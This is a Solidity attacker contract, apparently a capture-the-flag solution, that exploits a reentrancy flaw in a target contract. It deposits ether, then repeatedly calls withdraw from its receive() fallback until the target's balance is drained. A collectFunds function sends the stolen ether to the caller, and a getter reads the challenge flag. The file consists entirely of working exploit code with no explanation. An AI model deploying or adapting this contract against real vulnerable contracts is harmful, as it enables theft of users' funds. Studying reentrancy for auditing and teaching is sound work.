// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

interface IReentrancy {
    function deposit() external payable;
    function withdraw(uint256 _amount) external;
    function getBalance() external view returns (uint256);
    function getFlag(uint256 _index) external view returns (string memory);
}

contract AttackReentrancy {
    IReentrancy public target;
    uint256 public amount;

    constructor(address _target) {
        target = IReentrancy(_target);
    }

    function attack() external payable {
        amount = msg.value;
        target.deposit{value: msg.value}();
        target.withdraw(msg.value);
    }

    receive() external payable {
        if (address(target).balance >= amount) {
            target.withdraw(amount);
        }
    }

    function collectFunds() external {
        payable(msg.sender).transfer(address(this).balance);
    }

    function getFlag1() external view returns (string memory) {
        return target.getFlag(1);
    }
}
